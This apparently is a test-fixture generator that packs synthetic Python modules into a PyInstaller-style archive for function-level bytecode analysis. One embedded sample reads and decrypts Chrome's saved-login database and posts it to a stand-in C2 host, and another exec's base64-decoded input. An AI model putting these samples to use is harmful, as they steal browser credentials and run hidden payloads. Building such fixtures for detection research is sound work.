# Fonksiyon duzeyi .pyc analizi icin PyInstaller benzeri ornek (zararsiz, yapay). Kullanim: build_pyc.py <stub_pe> <cikis> (kod nesneleri CALISAN Python surumunde uretilir)
import sys, zlib, marshal, struct
stub, dest = sys.argv[1], sys.argv[2]; pyver = 300 + sys.version_info.minor
MAGIC = b'MEI\x0c\x0b\x0a\x0b\x0e'; PYMAGIC = bytes([0x6f, 0x0d, 0x0d, 0x0a])
SRC_MAIN = r'''
import requests, win32crypt
def steal():
    p = 'C:\\Users\\x\\AppData\\Local\\Google\\Chrome\\User Data\\Default\\Login Data'
    d = win32crypt.CryptUnprotectData(open(p, 'rb').read())
    requests.post('http://c2.example.test/g', data=d)
def fine():
    return requests.get('http://example.test/')
'''
SRC_DYN = "import base64\ndef load(s):\n    exec(base64.b64decode(s))\n"
SRC_SPLIT = "import requests\ndef read():\n    return 'C:\\\\Users\\\\x\\\\AppData\\\\Local\\\\Google\\\\Chrome\\\\User Data\\\\Default\\\\Login Data'\ndef send(d):\n    requests.post('http://example.test/x', data=d)\n"
SRC_CLEAN = "def add(a, b):\n    return a + b\nprint(add(1, 2))\n"
def raw(src, name): return marshal.dumps(compile(src, name, 'exec'))
pz = bytearray(b'PYZ\0' + PYMAGIC + b'\0\0\0\0'); toc = []
for nm, b in [('loader', raw(SRC_DYN, 'loader.py')), ('splitmod', raw(SRC_SPLIT, 'splitmod.py')), ('cleanmod', raw(SRC_CLEAN, 'cleanmod.py'))]:
    z = zlib.compress(b); toc.append((nm, (0, len(pz), len(z)))); pz += z
tocoff = len(pz); pz += marshal.dumps(toc); pz[8:12] = struct.pack('>I', tocoff)
data = bytearray(); ents = []
def add(name, typ, blob, comp):
    pos = len(data); c = zlib.compress(blob) if comp else blob; data.extend(c); ents.append((name, typ, pos, len(c), len(blob), 1 if comp else 0))
add('main', 's', raw(SRC_MAIN, 'main.py'), True); add('PYZ-00.pyz', 'z', bytes(pz), False)
tocbytes = b''
for name, typ, pos, csz, usz, fl in ents:
    nb = name.encode() + b'\0'; el = 18 + len(nb); el += (-el) % 16; tocbytes += struct.pack('!iIIIBc', el, pos, csz, usz, fl, typ.encode()) + nb + b'\0' * (el - 18 - len(nb))
toc_pos = len(data); data.extend(tocbytes); pkglen = len(data) + 88
cookie = MAGIC + struct.pack('!iiii', pkglen, toc_pos, len(tocbytes), pyver) + ('libpython3.%d.so' % sys.version_info.minor).encode().ljust(64, b'\0')
open(dest, 'wb').write(open(stub, 'rb').read() + bytes(data) + cookie)
